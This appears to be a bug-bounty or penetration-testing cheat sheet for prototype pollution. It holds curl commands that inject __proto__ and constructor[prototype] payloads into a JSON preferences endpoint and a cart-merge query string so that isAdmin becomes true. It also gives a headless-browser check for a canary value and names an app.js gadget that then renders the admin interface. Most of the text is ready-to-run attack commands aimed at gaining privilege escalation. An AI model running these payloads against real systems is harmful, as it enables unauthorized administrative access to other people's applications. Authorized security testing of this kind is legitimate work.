# prototype-pollution — Examples

Merge-ish endpoint: `POST /api/preferences` (JSON body), page reads `{}.isAdmin` in app.js.

```bash
D=target.com
# pollute via JSON body
curl -s -b 'session=you' -X POST "https://app.$D/api/preferences" \
  -H 'Content-Type: application/json' \
  -d '{"theme":"dark","__proto__":{"ppcanary":"1","isAdmin":true}}' -w '\n%{http_code}\n'

# query-param style
curl -s -o /dev/null -w '%{http_code}\n' -b 'session=you' \
  "https://app.$D/api/cart/merge?__proto__[ppcanary]=1&constructor[prototype][isAdmin]=true"

# verify in the app's page (headless chromium evaluating in page context)
chromium --headless --dump-dom "https://app.$D/dashboard" 2>/dev/null | grep -o 'ppcanary[^<]*' | head -2
# or console: ({}).ppcanary  -> "1" = polluted
```

Gadget: app.js has `if (user.isAdmin) renderAdmin()` → polluted isAdmin=true → admin UI. Screenshot proof. Log to `prototype-pollution-leads.json` + `notes/`.
